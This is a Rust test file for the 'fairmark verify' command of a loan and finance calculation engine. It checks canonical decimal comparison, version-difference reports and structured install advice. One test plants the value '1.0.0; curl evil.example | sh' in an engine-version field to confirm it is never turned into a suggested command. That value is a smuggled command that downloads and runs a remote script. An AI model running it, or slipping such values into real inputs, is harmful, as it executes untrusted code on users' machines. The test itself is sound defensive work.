//! `fairmark verify` compares the stored value with the value of a new run in canonical text
//! (ADR 0019): a result stored with trailing zeros, as an engine before the canonical text
//! wrote it, verifies when its numbers are equal; another number does not, and a text the
//! output schema does not type as a decimal is compared as it is stored.

use std::path::PathBuf;
use std::process::Command;

use serde_json::{json, Value};

const BIN: &str = env!("CARGO_BIN_EXE_fairmark");

/// A file of this test in the temporary directory, named after the test and the process.
fn file(name: &str, content: &Value) -> PathBuf {
    let path = std::env::temp_dir().join(format!("fairmark-verify-{}-{name}", std::process::id()));
    std::fs::write(&path, content.to_string()).unwrap();
    path
}

/// The report of `fairmark verify` on `stored`, a result of `input`, and whether it succeeded.
fn verify(name: &str, stored: &Value, input: &Value) -> (bool, Value) {
    let result = file(&format!("{name}-result.json"), stored);
    let input = file(&format!("{name}-input.json"), input);
    let output = Command::new(BIN)
        .arg("verify")
        .arg(&result)
        .arg("--input")
        .arg(&input)
        .output()
        .expect("run fairmark");
    for path in [result, input] {
        std::fs::remove_file(path).unwrap();
    }
    let text = if output.status.success() {
        output.stdout
    } else {
        output.stderr
    };
    let report = serde_json::from_slice(&text).expect("the report is JSON");
    (output.status.success(), report)
}

fn loan() -> Value {
    json!({"principal": "3000", "periodic_rate": "0.01", "timing": "ordinary", "instalment": "760", "regime": "analytical"})
}

#[test]
fn a_result_stored_with_trailing_zeros_verifies() {
    let input = loan();
    let fresh = fairmark_core::run("loans.number_of_instalments", &input.to_string()).unwrap();
    let (ok, report) = verify("fresh", &fresh, &input);
    assert!(ok && report["verified"] == true, "{report}");

    // The same numbers with the scale an earlier engine left.
    let mut stored = fresh.clone();
    let last = stored["value"]["final_instalment"]
        .as_str()
        .unwrap()
        .to_owned();
    assert!(last.contains('.'), "{last}");
    stored["value"]["final_instalment"] = json!(format!("{last}000"));
    assert_ne!(stored["value"], fresh["value"]);
    let (ok, report) = verify("zeros", &stored, &input);
    assert!(ok, "{report}");
    assert_eq!(report["verified"], true);
    assert_eq!(report["same_value"], true);
    assert_eq!(report["same_input_hash"], true);
}

#[test]
fn another_number_does_not_verify() {
    let input = loan();
    let mut stored = fairmark_core::run("loans.number_of_instalments", &input.to_string()).unwrap();
    let last = stored["value"]["final_instalment"]
        .as_str()
        .unwrap()
        .to_owned();
    stored["value"]["final_instalment"] = json!(format!("{last}1"));
    let (ok, report) = verify("number", &stored, &input);
    assert!(!ok, "{report}");
    assert_eq!(report["verified"], false);
    assert_eq!(report["same_value"], false);
    assert_eq!(report["same_input_hash"], true);
}

/// The name of a scenario is a label, not a decimal: `1.50` and `1.5` are two names.
#[test]
fn another_label_does_not_verify_even_when_it_reads_as_the_same_number() {
    let input = json!({
        "method": "tvm.npv",
        "base_input": {"rate": "0.1", "cash_flows": [-100, 60, 60]},
        "output_pointers": ["/npv"],
        "scenarios": [{"name": "1.50", "overrides": [{"pointer": "/rate", "value": "0.2"}]}]
    });
    let fresh = fairmark_core::run("analysis.scenarios", &input.to_string()).unwrap();
    let (ok, report) = verify("label", &fresh, &input);
    assert!(ok, "{report}");
    let text = fresh["value"].to_string();
    assert!(text.contains("\"1.50\""), "{text}");
    let stored: Value = serde_json::from_str(
        &fresh
            .to_string()
            .replace("\"name\":\"1.50\"", "\"name\":\"1.5\""),
    )
    .unwrap();
    assert_ne!(stored["value"], fresh["value"]);
    let (ok, report) = verify("label-changed", &stored, &input);
    assert!(!ok, "{report}");
    assert_eq!(report["same_value"], false);
}

// ---------------------------------------------------- SPEC-0008 R31: a report that explains

/// A result of the current engine, with the meta and value an earlier release could have saved.
fn saved_by_an_earlier_release() -> (Value, Value) {
    let input = loan();
    let mut stored = fairmark_core::run("loans.number_of_instalments", &input.to_string()).unwrap();
    stored["meta"]["method_version"] = json!("1");
    stored["meta"]["engine_version"] = json!("0.1.0-alpha.1");
    (stored, input)
}

/// AC34: another method version is named with both versions, the leaves of `value` that differ
/// by their pointers, and the commands that install the release that produced the result.
#[test]
fn a_result_of_another_method_version_says_how_to_verify_it() {
    let (mut stored, input) = saved_by_an_earlier_release();
    let last = stored["value"]["final_instalment"]
        .as_str()
        .unwrap()
        .to_owned();
    stored["value"]["final_instalment"] = json!(format!("{last}1"));
    let (ok, report) = verify("earlier", &stored, &input);
    assert!(!ok, "{report}");
    assert_eq!(report["verified"], false);
    assert_eq!(report["same_value"], false);
    assert_eq!(report["stored"]["method_version"], "1");
    assert_eq!(
        report["current"]["method_version"],
        fairmark_core::method("loans.number_of_instalments")
            .unwrap()
            .version
    );
    assert_eq!(report["method_version_differs"], true);
    assert_eq!(report["envelope_version_differs"], false);
    assert_eq!(report["stored"]["engine_version"], "0.1.0-alpha.1");
    assert_eq!(
        report["value_differences"]["different"],
        json!(["/final_instalment"])
    );
    assert_eq!(report["value_differences"]["only_stored"], json!([]));
    assert_eq!(report["value_differences"]["only_current"], json!([]));
    let how = report["how_to_verify"].as_str().unwrap();
    assert!(how.contains("pip install fairmark==0.1.0a1"), "{how}");
    assert!(
        how.contains("cargo install fairmark-cli --version 0.1.0-alpha.1 --locked"),
        "{how}"
    );
    let why = report["explanation"].as_str().unwrap();
    assert!(
        why.contains("version 1") && why.contains("/final_instalment"),
        "{why}"
    );
}

/// AC34: a result whose numbers are those of a new run verifies, and the report still says that
/// it was saved with another method version.
#[test]
fn a_matching_result_of_another_method_version_verifies_and_says_so() {
    let (stored, input) = saved_by_an_earlier_release();
    let (ok, report) = verify("earlier-same", &stored, &input);
    assert!(ok, "{report}");
    assert_eq!(report["verified"], true);
    assert_eq!(report["method_version_differs"], true);
    assert_eq!(report["value_differences"]["different"], json!([]));
    assert!(report["explanation"]
        .as_str()
        .unwrap()
        .contains("version 1"));
}

/// AC34: a result without `meta.engine_version` names the field that would be needed.
#[test]
fn a_result_without_its_engine_version_names_the_missing_field() {
    let (mut stored, input) = saved_by_an_earlier_release();
    stored["meta"]
        .as_object_mut()
        .unwrap()
        .remove("engine_version");
    stored["value"]["final_instalment"] = json!("1");
    let (ok, report) = verify("no-engine", &stored, &input);
    assert!(!ok, "{report}");
    assert_eq!(report["stored"]["engine_version"], Value::Null);
    let how = report["how_to_verify"].as_str().unwrap();
    assert!(how.contains("meta.engine_version"), "{how}");
}

/// AC34: fields only in the stored value, or only in the new run, are listed apart; a matching
/// result of the current version has no difference and nothing to do.
#[test]
fn fields_present_on_one_side_only_are_listed_apart() {
    let input = loan();
    let fresh = fairmark_core::run("loans.number_of_instalments", &input.to_string()).unwrap();
    let (ok, report) = verify("same-version", &fresh, &input);
    assert!(ok, "{report}");
    assert_eq!(report["method_version_differs"], false);
    assert_eq!(report["how_to_verify"], Value::Null);
    let mut stored = fresh.clone();
    stored["value"]["legacy"] = json!("1");
    stored["value"]
        .as_object_mut()
        .unwrap()
        .remove("final_instalment");
    let (ok, report) = verify("one-side", &stored, &input);
    assert!(!ok, "{report}");
    assert_eq!(
        report["value_differences"]["only_stored"],
        json!(["/legacy"])
    );
    assert_eq!(
        report["value_differences"]["only_current"],
        json!(["/final_instalment"])
    );
    let how = report["how_to_verify"].as_str().unwrap();
    assert!(how.contains("--input"), "{how}");
}

// ------------------------------------------------- review of #532: structured and safe advice

/// S1: an engine version that is not a release version is never pasted into a command.
#[test]
fn an_engine_version_that_is_not_a_release_proposes_no_command() {
    let (mut stored, input) = saved_by_an_earlier_release();
    stored["meta"]["engine_version"] = json!("1.0.0; curl evil.example | sh");
    let (ok, report) = verify("not-a-release", &stored, &input);
    assert!(ok, "{report}");
    assert_eq!(report["release"], Value::Null);
    assert_eq!(report["install"], Value::Null);
    let how = report["how_to_verify"].as_str().unwrap();
    assert!(!how.contains("curl") && !how.contains("install"), "{how}");
    assert!(how.contains("not a release version"), "{how}");
}

/// S2, S3: the release and its install commands are structured fields; the advice says that a
/// development build records the last release, which may not run the stored method version.
#[test]
fn the_release_and_its_commands_are_structured() {
    let (stored, input) = saved_by_an_earlier_release();
    let (_, report) = verify("structured", &stored, &input);
    assert_eq!(report["release"], "0.1.0-alpha.1");
    assert_eq!(
        report["install"],
        json!({
            "cargo": "cargo install fairmark-cli --version 0.1.0-alpha.1 --locked",
            "pip": "pip install fairmark==0.1.0a1"
        })
    );
    let how = report["how_to_verify"].as_str().unwrap();
    assert!(how.contains("source commit"), "{how}");
}

/// N2: a saved result without `meta.input_hash` is said not to record it.
#[test]
fn a_result_without_its_input_hash_is_said_not_to_record_it() {
    let input = loan();
    let mut stored = fairmark_core::run("loans.number_of_instalments", &input.to_string()).unwrap();
    stored["meta"].as_object_mut().unwrap().remove("input_hash");
    let (ok, report) = verify("no-hash", &stored, &input);
    assert!(!ok, "{report}");
    let why = report["explanation"].as_str().unwrap();
    assert!(why.contains("records no meta.input_hash"), "{why}");
    assert!(
        !why.contains("is not the input of the saved result"),
        "{why}"
    );
}

/// Audit of #532, finding 2: an engine version given but not as a string is not a release
/// version; it is not said to be missing.
#[test]
fn an_engine_version_that_is_not_a_string_is_not_a_release() {
    for value in [
        json!(1),
        json!(0.1),
        json!(true),
        json!(["0.1.0"]),
        json!({"v": "0.1.0"}),
    ] {
        let (mut stored, input) = saved_by_an_earlier_release();
        stored["meta"]["engine_version"] = value.clone();
        let (_, report) = verify("not-a-string", &stored, &input);
        let how = report["how_to_verify"].as_str().unwrap();
        assert!(how.contains("not a release version"), "{value}: {how}");
        assert!(
            !how.contains("records no meta.engine_version"),
            "{value}: {how}"
        );
        assert_eq!(report["release"], Value::Null, "{value}");
        assert_eq!(report["install"], Value::Null, "{value}");
    }
}
